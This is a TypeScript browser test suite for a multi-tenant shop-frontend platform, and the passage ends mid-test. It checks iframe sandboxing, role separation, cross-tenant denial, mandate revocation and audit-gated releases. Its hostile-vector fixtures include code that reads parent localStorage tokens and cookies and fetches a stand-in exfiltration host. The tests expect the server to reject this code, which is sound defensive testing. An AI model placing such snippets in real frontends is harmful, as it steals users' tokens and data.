/**
 * Browser verification of the Glass platform against a running shop server, with the real quality runner in between:
 * - hostile and incomplete sources, isolation, role separation, cross-tenant denial, mandate revocation
 * - nothing goes live without the signed audit of its exact digest; a build, layout or keyboard fault is measured and blocks it
 * - one generator for a retail shop in three directions and languages (EN, DE, FR; EUR and JPY), a rental fleet and a foreign Wasm model
 * - locked regions survive a rebuild in another direction in the live frame
 * - Controlled Workspace Renderer and the design dock in Studio; the dock stays closed for buyers
 * - one action above a mandate's threshold that a second employee approves in Studio
 */
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import fs from "node:fs";
import { promisify } from "node:util";

type Login = { email: string; password: string };

type TenantFixture = {
  id: string;
  email: string;
  password: string;
  token: string;
  modelId: string;
  offerId: string;
  shopper: Login;
  approver?: Login;
};

type GlassFixture = {
  base: string;
  axePath: string;
  dtcTenant: TenantFixture;
  fleetTenant: TenantFixture;
  holdoutTenant: TenantFixture;
  revokedPrincipalId: string;
  /** Command that starts scripts/glass_qa_runner.py. */
  runner: string[];
  summaryOut?: string;
};

type Release = { digest: string; runId: string };

async function httpJson(
  base: string,
  route: string,
  tenant: TenantFixture,
  body?: unknown,
  method?: string,
  extraHeaders?: Record<string, string>,
): Promise<{ status: number; json: Record<string, any> }> {
  const res = await fetch(`${base}${route}`, {
    method: method ?? (body !== undefined ? "POST" : "GET"),
    headers: {
      "Content-Type": "application/json",
      Authorization: `Bearer ${tenant.token}`,
      "x-tenant": tenant.id,
      ...(extraHeaders ?? {}),
    },
    body: body === undefined ? undefined : JSON.stringify(body),
  });
  const text = await res.text();
  let parsed: Record<string, any>;
  try {
    parsed = JSON.parse(text);
  } catch {
    parsed = { raw: text };
  }
  return { status: res.status, json: parsed };
}

const GLASS = "/api/merchant/commerce/glass";
const LOCKED_HERO = '<p class="vy-tagline">Seit 1904 in Familienhand</p>';

/** Starts a build and checks that it is stored but may not go live yet. */
async function build(
  base: string,
  tenant: TenantFixture,
  body: Record<string, unknown>,
): Promise<Release> {
  const res = await httpJson(base, `${GLASS}/runs`, tenant, {
    role: "builder",
    modelLockId: tenant.modelId,
    ...body,
  });
  assert.equal(res.status, 200, JSON.stringify(res.json));
  assert.deepEqual(res.json.promotion, {
    allowed: false,
    reason: "auditMissing",
  });
  assert.equal(res.json.run.checks.build, "not_run");
  assert.equal(res.json.run.checks.browserAudit, "not_run");
  return { digest: res.json.artifact.digest, runId: res.json.run.id };
}

/** Lets the real quality runner work off the queue of one shop. */
async function measure(fixture: GlassFixture, tenant: TenantFixture) {
  const [command, ...args] = fixture.runner;
  const { stdout } = await promisify(execFile)(
    command,
    [...args, "--base", fixture.base, "--tenant", tenant.id],
    { maxBuffer: 16 * 1024 * 1024 },
  );
  return stdout
    .split("\n")
    .filter((line) => line.startsWith("{"))
    .map((line) => JSON.parse(line) as Record<string, any>);
}

async function promote(
  base: string,
  tenant: TenantFixture,
  surface: string,
  expectedActiveDigest: string | null,
  candidateDigest: string,
) {
  return httpJson(base, `${GLASS}/promote`, tenant, {
    role: "operator",
    surface,
    expectedActiveDigest,
    candidateDigest,
  });
}

/** Builds, has the page measured and puts it live, the way a merchant does. */
async function release(
  fixture: GlassFixture,
  tenant: TenantFixture,
  body: { surface: string } & Record<string, unknown>,
  expectedActive: string | null = null,
): Promise<string> {
  const { digest, runId } = await build(fixture.base, tenant, body);
  const early = await promote(
    fixture.base,
    tenant,
    body.surface,
    expectedActive,
    digest,
  );
  assert.equal(early.status, 409, "an unmeasured experience must not go live");
  const events = await measure(fixture, tenant);
  const { json } = await httpJson(
    fixture.base,
    `${GLASS}/runs/${runId}`,
    tenant,
  );
  assert.equal(json.promotion.allowed, true, JSON.stringify(events));
  assert.equal(json.run.checks.build.typecheckExitCode, 0);
  assert.equal(json.run.checks.build.network.denied, true);
  assert.equal(json.run.sandboxDriver, "local-docker");
  const live = await promote(
    fixture.base,
    tenant,
    body.surface,
    expectedActive,
    digest,
  );
  assert.equal(live.status, 200, JSON.stringify(live.json));
  return digest;
}

/** Sources of a shop's own frontend; each case breaks exactly one thing in them. */
function customFrontend(
  change: { app?: string; css?: string; operations?: string[] } = {},
) {
  const operations = change.operations ?? [
    "commit_agreement",
    "discover_offers",
    "request_quote",
  ];
  return {
    "src/App.tsx": `import { useState } from "react";
import { createFrameBridge, readFrameData, type FrameAction } from "@veyndo/headless";
import "./app.css";

const bridge = createFrameBridge();
const actions = readFrameData<FrameAction[]>("vy-actions", []);
const operations = readFrameData<{ operation: string }[]>("vy-operations", []);
${change.app ?? ""}

export function App() {
  const [receipt, setReceipt] = useState("no result yet");
  const run = async (operation: string) => {
    const action = actions.find((candidate) => candidate.verb === operation);
    if (!action) return setReceipt(operation + " is not available");
    setReceipt(JSON.stringify(await bridge.execute(action, { ...action.defaults })));
  };
  return (
    <main>
      <h1>Own frontend</h1>
      {operations.map(({ operation }) => (
        <button key={operation} type="button" data-operation={operation} onClick={() => void run(operation)}>
          {operation}
        </button>
      ))}
      <pre data-testid="glass-receipt">{receipt}</pre>
    </main>
  );
}
`,
    "src/app.css": `body { margin: 0; font: 16px system-ui; color: #111; background: #fff; }
main { padding: 16px; }
button { display: block; margin: 0 0 12px; padding: 10px 16px; }
pre { white-space: pre-wrap; overflow-wrap: anywhere; }
${change.css ?? ""}
`,
    "src/operations.json": JSON.stringify(
      operations.map((operation) => ({ operation })),
    ),
  };
}

async function runAxeAudit(
  target: { addScriptTag: Function; evaluate: Function },
  axePath: string,
  label: string,
  contextSelector?: string,
  scriptUrl?: string,
): Promise<number> {
  const axeSource = fs.readFileSync(axePath, "utf8");
  const alreadyLoaded = await target.evaluate(() =>
    Boolean((globalThis as any).axe),
  );
  if (!alreadyLoaded) {
    if (scriptUrl) {
      await target.addScriptTag({ url: scriptUrl });
    } else {
      await target.addScriptTag({ content: axeSource });
    }
  }
  const results = await target.evaluate((sel?: string) => {
    const axe = (globalThis as any).axe;
    return sel
      ? axe.run(document.querySelector(sel) ?? document)
      : axe.run(document);
  }, contextSelector);
  const violations = (results?.violations ?? []) as Array<{
    id: string;
    impact?: string;
    description: string;
    nodes: Array<{ target: string[]; failureSummary?: string }>;
  }>;
  if (violations.length > 0) {
    const summary = violations
      .map(
        (v) =>
          `${v.id} (${v.impact ?? "unknown"}): ${v.description} -> ${v.nodes
            .slice(0, 2)
            .map((n) => `${n.target.join(" ")}: ${n.failureSummary ?? ""}`)
            .join(" | ")}`,
      )
      .join("\n");
    assert.equal(
      violations.length,
      0,
      `axe-core failed for ${label} with ${violations.length} violations:\n${summary}`,
    );
  }
  return violations.length;
}

async function getIsolatedFrame(page: any): Promise<any> {
  const el = page.locator('[data-testid="isolated-glass-iframe"]');
  await el.waitFor({ state: "visible" });
  const handle = await el.elementHandle();
  assert.ok(handle, "isolated-glass-iframe element handle missing");
  const frame = await handle.contentFrame();
  assert.ok(frame, "isolated-glass-iframe Frame missing");
  return frame;
}

async function dismissPrivacyIfPresent(page: any) {
  const banner = page.getByRole("dialog", {
    name: /Datenschutzauswahl|Privacy/i,
  });
  const btn = banner.getByRole("button", {
    name: /Optionales ablehnen|Decline optional/i,
  });
  if (
    await btn.click({ timeout: 2500 }).then(
      () => true,
      () => false,
    )
  ) {
    await banner.waitFor({ state: "hidden", timeout: 3000 }).catch(() => {});
  }
}

// Committing needs a signed-in shopper; the shell sends their session, the frame never sees it.
async function signInShopper(page: any, tenant: TenantFixture) {
  const status = await page.evaluate(
    async ({ id, shopper }: Pick<TenantFixture, "id" | "shopper">) => {
      const post = (path: string, body: object, cart = "") =>
        fetch(path, {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            "x-tenant": id,
            "x-veyndo-customer-session": "1",
            ...(cart ? { "sw-context-token": cart } : {}),
          },
          body: JSON.stringify(body),
        });
      const cart = await (await post("/store-api/checkout/cart", {})).json();
      return (await post("/store-api/account/login", shopper, cart.token))
        .status;
    },
    { id: tenant.id, shopper: tenant.shopper },
  );
  assert.equal(status, 200);
  await page.reload({ waitUntil: "networkidle" });
  await dismissPrivacyIfPresent(page);
}

/** Own frontends with one fault each: the measured result names it and the version cannot go live. */
async function customFrontends(fixture: GlassFixture, tenant: TenantFixture) {
  // The fleet model has no catalogue, so its shop page needs a quote and a commitment.
  const operations = ["commit_agreement", "request_quote"];
  const cases = [
    { name: "sound", files: customFrontend({ operations }), fault: null },
    {
      name: "typeError",
      files: customFrontend({
        operations,
        app: 'export const total: number = "text";',
      }),
      fault: /TS2322/,
    },
    {
      name: "tooWideOnPhones",
      files: customFrontend({ operations, css: "main { width: 600px; }" }),
      fault: /mobile: page \(\d+px wide\) does not fit/,
    },
    {
      name: "hiddenOperation",
      files: customFrontend({
        operations,
        css: "[data-operation=commit_agreement] { display: none; }",
      }),
      fault: /'commit_agreement' cannot be reached with the keyboard/,
    },
    {
      name: "invisibleFocus",
      files: customFrontend({ operations, css: "button { outline: none; }" }),
      fault: /the focus is not visible/,
    },
  ];
  const results: Record<string, unknown> = {};
  for (const { name, files, fault } of cases) {
    const { runId } = await build(fixture.base, tenant, {
      surface: "storefront",
      customFiles: files,
    });
    await measure(fixture, tenant);
    const { json } = await httpJson(
      fixture.base,
      `${GLASS}/runs/${runId}`,
      tenant,
    );
    const { run, promotion } = json;
    const measuredBuild = run.checks.build;
    assert.equal(typeof measuredBuild.typecheckExitCode, "number", name);
    if (fault) {
      assert.equal(run.state, "failed", name);
      assert.match(run.error, fault, name);
      assert.equal(promotion.allowed, false, name);
      const refused = await promote(
        fixture.base,
        tenant,
        "storefront",
        null,
        run.candidateDigest,
      );
      assert.equal(refused.status, 409, name);
    } else {
      assert.equal(run.state, "verified", run.error ?? name);
      assert.equal(promotion.allowed, true);
      const { json: stored } = await httpJson(
        fixture.base,
        `${GLASS}/artifacts/${run.candidateDigest}`,
        tenant,
      );
      const names = stored.artifact.sbom.components.map((c: any) => c.name);
      assert.deepEqual(names, [
        "@veyndo/headless",
        "react",
        "react-dom",
        "scheduler",
      ]);
    }
    results[name] = {
      state: run.state,
      typecheckExitCode: measuredBuild.typecheckExitCode,
      error: run.error,
    };
  }
  return results;
}

/** The dock of the merchant preview sends the region the person picked, by list or by click. */
async function proposeInStudio(adminPage: any) {
  const frame = await getIsolatedFrame(adminPage);
  await frame.locator("#studio-bar").waitFor({ state: "visible" });
  const region = frame.locator("#studio-region");
  await frame.locator('[data-region="brandHero"]').click();
  assert.equal(await region.inputValue(), "brandHero");
  const banner = adminPage.locator('[data-testid="studio-proposal-banner"]');
  const dismiss = adminPage.locator(
    '[data-testid="studio-proposal-dismiss-btn"]',
  );
  const seen: string[] = [];
  const preview = adminPage.locator('[data-testid="isolated-glass-iframe"]');
  for (const picked of ["receipt", "actions"]) {
    // The dock sticks to the lower edge of the frame; bring that edge into view like a person would.
    await preview.evaluate((element: Element) =>
      element.scrollIntoView({ block: "center" }),
    );
    await region.selectOption(picked);
    await frame.locator("#studio-input").fill(`Larger text in ${picked}`);
    await frame.locator("#studio-submit").click();
    await banner.waitFor({ state: "visible" });
    const text = await banner.textContent();
    assert.ok(text.includes(`: ${picked}`), text);
    assert.ok(text.includes(`Larger text in ${picked}`), text);
    seen.push(picked);
    await dismiss.click();
  }
  return { dockVisible: true, proposedRegions: seen };
}

/** The German page names every control in German and shows each currency with its own decimals. */
async function quoteInGerman(frame: any) {
  const visible: string = await frame.evaluate(() => document.body.innerText);
  assert.match(visible, /Was möchten Sie tun\?/);
  assert.match(visible, /Vereinbarung abschließen/);
  assert.doesNotMatch(
    visible,
    /Request quote|Quantity|Receipt|Awaiting|Commit agreement|Available actions/i,
  );
  const totals: Record<string, string> = {};
  // The model publishes 19 % tax: the shopper's total contains it, the unit price is the published one.
  for (const [offer, unit, shown] of [
    ["offer-dtc@", "25,00 €", "29,75 €"],
    ["offer-dtc-jpy@", "2.500 ¥", "2.975 ¥"],
  ]) {
    const card = frame.locator("article", {
      has: frame.locator(`[data-action-id^="request_quote:${offer}"]`),
    });
    const hint = card.locator('[data-hint$="unitMinor"]').first();
    assert.equal(normalSpaces(await hint.textContent()), unit);
    await card.locator("button").click();
    const summary = frame.locator("#receipt-summary");
    await summary.getByText(shown.split(" ")[0], { exact: false }).waitFor();
    assert.ok(
      normalSpaces(await summary.textContent()).includes(shown),
      `${offer}: ${await summary.textContent()}`,
    );
    totals[offer] = shown;
  }
  return { locale: "de", totals };
}

const normalSpaces = (text: string | null) =>
  (text ?? "").replace(/[\u00a0\u202f]/g, " ").trim();

/** Signs in to the Studio and opens the controlled workspace. */
async function openStudioWorkspace(
  page: any,
  fixture: GlassFixture,
  login: Login,
) {
  const studio = `${fixture.base}/?shop=${fixture.dtcTenant.id}`;
  await page.goto(`${studio}#merchant`, { waitUntil: "networkidle" });
  await page.getByRole("textbox", { name: /E-Mail|Email/i }).fill(login.email);
  await page
    .getByRole("textbox", { name: /^Passwort|^Password/i })
    .fill(login.password);
  await page
    .getByRole("button", { name: /^Anmelden$|^Sign in$/i })
    .last()
    .click();
  await page.getByRole("button", { name: /Abmelden|Sign out/i }).waitFor();
  await page.goto(`${studio}&studio=modularCommerce#merchant`, {
    waitUntil: "domcontentloaded",
  });
}

/** The owner's action exceeds the threshold of the owner's mandate, waits in the mandate queue, and runs once after a second employee approved it. */
async function approveInStudio(
  browser: any,
  fixture: GlassFixture,
  ownerPage: any,
) {
  const shop = fixture.dtcTenant;
  assert.ok(shop.approver, "the suite invites a second employee");
  const limited = await httpJson(
    fixture.base,
    "/api/merchant/commerce/eis/setup",
    shop,
    {
      mandates: [
        {
          id: "mandate-self",
          principalId: "@self",
          role: "merchant",
          allowedActions: ["*"],
          approvalThresholdMinor: 100,
          active: true,
        },
      ],
    },
  );
  assert.equal(limited.status, 200, JSON.stringify(limited.json));
  const quoted = await httpJson(
    fixture.base,
    "/api/merchant/commerce/eis/execute",
    shop,
    {
      verb: "request_quote",
      idempotencyKey: "approval-quote",
      args: {
        offerId: shop.offerId,
        offerVersion: 1,
        valuationInput: {
          selectionKey: shop.offerId,
          unitMinor: 2500,
          quantity: 1,
          usageUnits: 0,
          taxBps: 0,
          currency: "EUR",
        },
      },
    },
  );
  assert.equal(quoted.status, 200, JSON.stringify(quoted.json));

  const card = ownerPage.locator(
    '[data-testid="controlled-workspace-renderer"]',
  );
  const refresh = card.locator('[data-testid="controlled-refresh-btn"]');
  await refresh.click();
  const commit = card.locator('[data-action-id="commit_agreement"]');
  await commit.locator("summary").click();
  await commit
    .locator("details input")
    .fill(JSON.stringify({ quoteId: quoted.json.result.quote.id }));
  const run = async () => {
    const answer = ownerPage.waitForResponse((r: any) =>
      r.url().endsWith("/commerce/eis/execute"),
    );
    await commit.getByRole("button").last().click();
    return (await answer).status() as number;
  };
  const refused = await run();
  assert.equal(refused, 403, "above the threshold the action waits");
  const own = card.locator('[data-testid="mandate-queue"] li');
  await own.first().waitFor();
  assert.equal(await own.count(), 1);
  assert.equal(await own.getAttribute("data-approval-state"), "requested");
  assert.equal(
    await own.getByRole("button").count(),
    0,
    "nobody approves their own action",
  );

  const context = await browser.newContext({
    viewport: { width: 1280, height: 800 },
  });
  const page = await context.newPage();
  page.setDefaultTimeout(20000);
  await openStudioWorkspace(page, fixture, shop.approver);
  const open = page.locator('[data-testid="mandate-queue"] li');
  await open.first().waitFor();
  const approval = page.waitForResponse((r: any) =>
    r.url().endsWith("/commerce/eis/execute"),
  );
  await open.getByRole("button").click();
  assert.equal((await approval).status(), 200);
  await page
    .locator('[data-testid="mandate-queue"] li[data-approval-state="approved"]')
    .waitFor();
  await context.close();

  // The form kept the digest the refusal named, so the owner only runs the action again.
  const passed = await run();
  assert.equal(passed, 200, "the approved action runs");
  await card
    .locator('[data-testid="controlled-receipt"]')
    .getByText("kernel.agreement.committed")
    .first()
    .waitFor();
  await own.first().waitFor({ state: "detached" });
  return { refused, passed, approvals: 1 };
}

async function main() {
  const fixturePath = process.env.GLASS_FIXTURE;
  assert.ok(fixturePath, "GLASS_FIXTURE path env var required");
  const fixture = JSON.parse(
    fs.readFileSync(fixturePath, "utf8"),
  ) as GlassFixture;
  assert.match(
    fixture.base,
    /^http:\/\/127\.0\.0\.1:\d+$/,
    "loopback base required",
  );
  assert.ok(
    fs.existsSync(fixture.axePath),
    `axe-core missing at ${fixture.axePath}`,
  );

  assert.ok(
    process.env.BROWSER_MODULE,
    "BROWSER_MODULE required; scripts/testing/runtime.py finds the pinned Playwright",
  );
  const { chromium } = await import(process.env.BROWSER_MODULE);
  const browser = await chromium.launch({ headless: true });

  const evidence: Record<string, any> = {
    a4HostileAndIsolation: {},
    twoWorlds: { dtcDirections: [], fleet: {}, holdoutWasm: {} },
    adminControlledRenderer: {},
    embedSurface: {},
  };

  try {
    // -------------------------------------------------------------------------
    // 1. (A4) Hostile UI, Sandbox Isolation, Role Separation, Cross-Tenant & Scope Revocation
    // -------------------------------------------------------------------------
    const hostileVectors = [
      {
        name: "parent_storage_escape",
        reason: /window\.parent\.localStorage/,
        files: {
          "dist/index.html":
            '<html><body><script>const x = window.parent.localStorage.getItem("rac-token");</script></body></html>',
        },
      },
      {
        name: "cookie_and_fs_exfil",
        reason: /document\.cookie|node:fs/,
        files: {
          "src/Evil.tsx":
            'import fs from "node:fs"; export function E(){ return document.cookie + "sk_live_abc"; }',
        },
      },
      {
        name: "egress_violation",
        reason: /egress policy violation/,
        files: {
          "src/Beacon.tsx":
            'export function B(){ return fetch("https://evil.exfil.example/steal"); }',
        },
      },
    ];

    const releaseBefore = await fetch(`${fixture.base}/release/status`);
    assert.equal(
      (await releaseBefore.json()).releaseLedger.designAuditsPassed,
      false,
    );

    for (const vec of hostileVectors) {
      const res = await httpJson(
        fixture.base,
        "/api/merchant/commerce/glass/runs",
        fixture.dtcTenant,
        {
          role: "builder",
          modelLockId: fixture.dtcTenant.modelId,
          directionId: "editorial",
          surface: "storefront",
          customFiles: { ...customFrontend(), ...vec.files },
        },
      );
      assert.equal(
        res.status,
        400,
        `hostile vector ${vec.name} should return 400`,
      );
      assert.match(JSON.stringify(res.json), vec.reason, vec.name);
    }

    // The server derives the mandatory operations; no path accepts sources without them.
    const incomplete = await httpJson(
      fixture.base,
      `${GLASS}/runs`,
      fixture.dtcTenant,
      {
        role: "builder",
        modelLockId: fixture.dtcTenant.modelId,
        surface: "storefront",
        customFiles: customFrontend({
          app: "// commit_agreement",
          operations: ["discover_offers", "request_quote"],
        }),
      },
    );
    assert.equal(incomplete.status, 400, JSON.stringify(incomplete.json));
    assert.match(
      JSON.stringify(incomplete.json),
      /omits the mandatory operation 'commit_agreement'/,
    );

    // Only the quality runner signs measurements, and only the server issues frame passes.
    const claim = (signature?: string) =>
      fetch(`${fixture.base}/api/glass/quality/claim`, {
        method: "POST",
        headers: {
          "content-type": "application/json",
          ...(signature ? { "x-glass-runner-signature": signature } : {}),
        },
        body: JSON.stringify({ runnerId: "intruder" }),
      });
    assert.equal((await claim()).status, 401);
    const now = Math.floor(Date.now() / 1000);
    assert.equal((await claim(`t=${now},v1=${"0".repeat(64)}`)).status, 401);

    // Role separation: operator denied builder codegen; builder denied CAS promotion/rollback
    const opCodegen = await httpJson(
      fixture.base,
      "/api/merchant/commerce/glass/runs",
      fixture.dtcTenant,
      {
        role: "operator",
        modelLockId: fixture.dtcTenant.modelId,
        directionId: "editorial",
        surface: "storefront",
      },
    );
    assert.equal(
      opCodegen.status,
      403,
      "operator must not execute builder codegen",
    );

    const editorialBody = {
      brandName: "NordAtelier DTC",
      directionId: "editorial",
      surface: "storefront",
      locale: "en",
      lockedOverrides: { brandHero: LOCKED_HERO },
    };
    const { digest: edDigest } = await build(
      fixture.base,
      fixture.dtcTenant,
      editorialBody,
    );
    const frameOf = (digest: string, pass = "") =>
      fetch(
        `${fixture.base}/store-api/commerce/glass/frame/${fixture.dtcTenant.id}/storefront/${digest}?shop=${fixture.dtcTenant.id}${pass}`,
      );
    assert.equal((await frameOf(edDigest)).status, 404, "not live yet");
    assert.equal(
      (await frameOf(edDigest, `&pass=${now + 900}.${"0".repeat(64)}`)).status,
      403,
      "a forged pass opens nothing",
    );

    const builderPromote = await httpJson(
      fixture.base,
      "/api/merchant/commerce/glass/promote",
      fixture.dtcTenant,
      {
        role: "builder",
        surface: "storefront",
        expectedActiveDigest: null,
        candidateDigest: edDigest,
      },
    );
    assert.equal(
      builderPromote.status,
      403,
      "builder must not promote deployments",
    );

    const claimed = await httpJson(
      fixture.base,
      `${GLASS}/artifacts/${edDigest}/audit`,
      fixture.dtcTenant,
      { passed: true, axeViolations: 0 },
    );
    assert.equal(claimed.status, 403, "a merchant cannot supply a result");
    // The same sources yield the same digest, so this release measures the build from above.
    assert.equal(
      await release(fixture, fixture.dtcTenant, editorialBody),
      edDigest,
    );
    const audit = await httpJson(
      fixture.base,
      `${GLASS}/artifacts/${edDigest}/audit`,
      fixture.dtcTenant,
    );
    assert.equal(audit.json.audit.passed, true);
    const measured = audit.json.audit.report;
    assert.equal(measured.result.axeViolations, 0);
    assert.equal(measured.result.keyboardNavPassed, true);
    assert.deepEqual(
      measured.result.viewports.map((v: any) => [v.viewport, v.widthPx]),
      [
        ["desktop", 1280],
        ["tablet", 768],
        ["mobile", 375],
      ],
    );
    assert.ok(
      measured.operations.length === 3 &&
        measured.operations.every((o: any) => o.byKeyboard && o.available),
      JSON.stringify(measured.operations),
    );
    for (const shot of audit.json.screenshots) {
      const image = await fetch(fixture.base + shot.url, {
        headers: {
          Authorization: `Bearer ${fixture.dtcTenant.token}`,
          "x-tenant": fixture.dtcTenant.id,
        },
      });
      assert.equal(image.headers.get("content-type"), "image/png");
      const width = Buffer.from(await image.arrayBuffer()).readUInt32BE(16);
      const expected = measured.result.viewports.find(
        (v: any) => v.viewport === shot.viewport,
      ).widthPx;
      assert.equal(width, expected);
      assert.equal((await fetch(fixture.base + shot.url)).status, 401);
    }
    const releaseAfter = await fetch(`${fixture.base}/release/status`);
    assert.equal(
      (await releaseAfter.json()).releaseLedger.designAuditsPassed,
      true,
    );

    // Changing a locked region needs the explicit override.
    const overwrite = await httpJson(
      fixture.base,
      `${GLASS}/runs`,
      fixture.dtcTenant,
      {
        role: "builder",
        modelLockId: fixture.dtcTenant.modelId,
        surface: "storefront",
        lockedOverrides: { brandHero: "<p>Other</p>" },
      },
    );
    assert.equal(overwrite.status, 409, JSON.stringify(overwrite.json));

    // Verify frame endpoint works cleanly without x-tenant header
    const frameResp = await frameOf(edDigest);
    const frameBody = await frameResp.text();
    assert.equal(
      frameResp.status,
      200,
      `glass frame HTTP ${frameResp.status}: ${frameBody}`,
    );
    assert.ok(
      frameBody.includes("actions-root"),
      "glass frame missing actions-root",
    );

    // Cross-tenant isolation check (fleetTenant token hitting dtcTenant header)
    const crossTenant = await httpJson(
      fixture.base,
      "/api/merchant/commerce/glass/artifacts",
      fixture.fleetTenant,
      undefined,
      "GET",
      { "x-tenant": fixture.dtcTenant.id },
    );
    assert.ok(
      crossTenant.status === 401 || crossTenant.status === 403,
      `cross-tenant read must fail, got ${crossTenant.status}`,
    );

    // Invalid EIS verb rejected before any DB write
    const badVerb = await httpJson(
      fixture.base,
      "/api/merchant/commerce/eis/execute",
      fixture.dtcTenant,
      {
        verb: "nonexistent_evil_verb",
        args: {},
        idempotencyKey: "a4-bad-verb",
      },
    );
    assert.equal(
      badVerb.status,
      400,
      "unknown EIS verb must be rejected with 400",
    );

    // Mid-flow mandate revocation check for dedicated revocable principal
    const beforeRevoke = await httpJson(
      fixture.base,
      "/api/merchant/commerce/eis/execute",
      fixture.dtcTenant,
      {
        verb: "request_quote",
        principalId: fixture.revokedPrincipalId,
        idempotencyKey: "a4-before-revoke",
        args: {
          offerId: fixture.dtcTenant.offerId,
          offerVersion: 1,
          valuationInput: {
            selectionKey: fixture.dtcTenant.offerId,
            unitMinor: 1900,
            quantity: 1,
            usageUnits: 0,
            taxBps: 1900,
            currency: "EUR",
          },
        },
      },
    );
    assert.equal(
      beforeRevoke.status,
      200,
      "revocable principal allowed before revoke",
    );
    const preRevokeQuoteId = beforeRevoke.json.result.quote.id as string;

    const revokeRes = await httpJson(
      fixture.base,
      "/api/merchant/commerce/eis/setup",
      fixture.dtcTenant,
      {
        revokeMandates: [`mandate-${fixture.revokedPrincipalId}`],
      },
    );
    assert.equal(revokeRes.status, 200, JSON.stringify(revokeRes.json));

    const afterRevoke = await httpJson(
      fixture.base,
      "/api/merchant/commerce/eis/execute",
      fixture.dtcTenant,
      {
        verb: "commit_agreement",
        principalId: fixture.revokedPrincipalId,
        idempotencyKey: "a4-after-revoke",
        args: { quoteId: preRevokeQuoteId },
      },
    );
    assert.equal(
      afterRevoke.status,
      403,
      "revoked mandate must block mid-flow commit with 403",
    );

    // Live browser sandbox origin="null" & DOM boundary proof on isolated iframe
    const a4Ctx = await browser.newContext({
      viewport: { width: 1280, height: 800 },
    });
    const a4Page = await a4Ctx.newPage();
    a4Page.setDefaultTimeout(20000);
    await a4Page.goto(
      `${fixture.base}/?shop=${fixture.dtcTenant.id}#commerce-flow`,
      {
        waitUntil: "networkidle",
      },
    );
    await dismissPrivacyIfPresent(a4Page);
    await a4Page.evaluate(() => {
      try {
        localStorage.setItem("rac-secret-probe", "top-secret-parent-token");
      } catch {}
    });
    const iframeEl = a4Page.locator('[data-testid="isolated-glass-iframe"]');
    await iframeEl.waitFor({ state: "visible" });
    const sandboxAttr = await iframeEl.getAttribute("sandbox");
    assert.equal(sandboxAttr, "allow-scripts allow-forms");
    const a4Frame = await getIsolatedFrame(a4Page);
    await a4Frame.locator("#actions-root").waitFor({ state: "visible" });

    const domIsolation = await a4Frame.evaluate(() => {
      let parentAccessError = "";
      try {
        const val = (window.parent as any).localStorage.getItem(
          "rac-secret-probe",
        );
        parentAccessError = `LEAKED:${val}`;
      } catch (e: any) {
        parentAccessError = e?.name || String(e);
      }
      let cookieAccessError = "";
      try {
        cookieAccessError =
          document.cookie === "" ? "empty" : `LEAKED:${document.cookie}`;
      } catch (e: any) {
        cookieAccessError = e?.name || String(e);
      }
      return {
        origin: window.origin,
        cookieAccessError,
        parentAccessError,
      };
    });
    assert.equal(
      domIsolation.origin,
      "null",
      "sandboxed iframe must have opaque origin 'null'",
    );
    assert.ok(
      domIsolation.cookieAccessError === "SecurityError" ||
        domIsolation.cookieAccessError === "empty",
      `sandboxed iframe must block cookie reads, got ${domIsolation.cookieAccessError}`,
    );
    assert.equal(
      domIsolation.parentAccessError,
      "SecurityError",
      "parent DOM/localStorage read from iframe must throw SecurityError",
    );
    assert.equal(
      await a4Frame.locator("#studio-bar").isVisible(),
      false,
      "buyers never see the design dock",
    );
    await a4Ctx.close();

    evidence.a4HostileAndIsolation = {
      hostileVectorsRejected: hostileVectors.length,
      roleSeparationEnforced: true,
      crossTenantStatus: crossTenant.status,
      revokedMandateStatus: afterRevoke.status,
      iframeSandboxAttr: sandboxAttr,
      iframeOrigin: domIsolation.origin,
      cookieIsolation: domIsolation.cookieAccessError,
      parentStorageError: domIsolation.parentAccessError,
    };

    // -------------------------------------------------------------------------
    // 2. same_generator_two_worlds:
    //    (a) DTC Storefront in 3 directions (editorial / utilitarian / expressive)
    //        across Desktop (1280x800) + Mobile (375x812) + axe-core + reload receipt
    //    (b) Non-shop Equipment Fleet + Holdout Foreign Wasm (0 catalog/customers)
    // -------------------------------------------------------------------------
    const dtcBgColors = new Set<string>();
    const directions = ["editorial", "utilitarian", "expressive"] as const;
    const languages = { editorial: "en", utilitarian: "de", expressive: "fr" };
    let currentExpectedActive: string | null = edDigest;

    for (const dir of directions) {
      let dirDigest = edDigest;
      if (dir !== "editorial") {
        dirDigest = await release(
          fixture,
          fixture.dtcTenant,
          {
            brandName: "NordAtelier DTC",
            directionId: dir,
            surface: "storefront",
            locale: languages[dir],
          },
          currentExpectedActive,
        );
        currentExpectedActive = dirDigest;
      }

      const viewportResults: Array<Record<string, any>> = [];
      for (const vp of [
        { name: "desktop", width: 1280, height: 800 },
        { name: "mobile", width: 375, height: 812 },
      ]) {
        const ctx = await browser.newContext({
          viewport: { width: vp.width, height: vp.height },
        });
        const page = await ctx.newPage();
        page.setDefaultTimeout(20000);
        await page.goto(
          `${fixture.base}/?shop=${fixture.dtcTenant.id}#commerce-flow`,
          {
            waitUntil: "networkidle",
          },
        );
        await dismissPrivacyIfPresent(page);
        if (dir === "expressive" && vp.name === "desktop")
          await signInShopper(page, fixture.dtcTenant);
        const frame = await getIsolatedFrame(page);
        await frame
          .locator(`.vy-shell[data-direction="${dir}"]`)
          .waitFor({ state: "visible" });

        await runAxeAudit(frame, fixture.axePath, `dtc-${dir}-${vp.name}`);
        const metrics = await frame.evaluate(() => {
          const cs = getComputedStyle(document.body);
          return {
            bg: cs.backgroundColor,
            fg: cs.color,
            font: cs.fontFamily,
            scrollWidth: document.documentElement.scrollWidth,
            innerWidth: window.innerWidth,
          };
        });
        assert.ok(
          metrics.scrollWidth <= metrics.innerWidth,
          `horizontal overflow in dtc-${dir}-${vp.name}: ${metrics.scrollWidth} > ${metrics.innerWidth}`,
        );
        dtcBgColors.add(metrics.bg);

        // The locked hero of the first build stands in every later one, whatever its direction and language.
        const hero = frame.locator('[data-region="brandHero"]');
        assert.equal(await hero.getAttribute("data-region-state"), "locked");
        assert.equal(
          (await hero.textContent())?.trim(),
          "Seit 1904 in Familienhand",
        );
        assert.equal(
          await frame.evaluate(() => document.documentElement.lang),
          languages[dir],
        );

        if (dir === "utilitarian" && vp.name === "desktop") {
          evidence.localization = await quoteInGerman(frame);
        }

        let agreementIdAfterReload: string | null = null;
        if (dir === "expressive" && vp.name === "desktop") {
          // Execute Request Quote -> Commit Agreement inside isolated iframe -> full browser reload!
          const quoteBtn = frame
            .locator('[data-action-id^="request_quote:offer-dtc@"]')
            .first();
          await quoteBtn.click();
          await frame
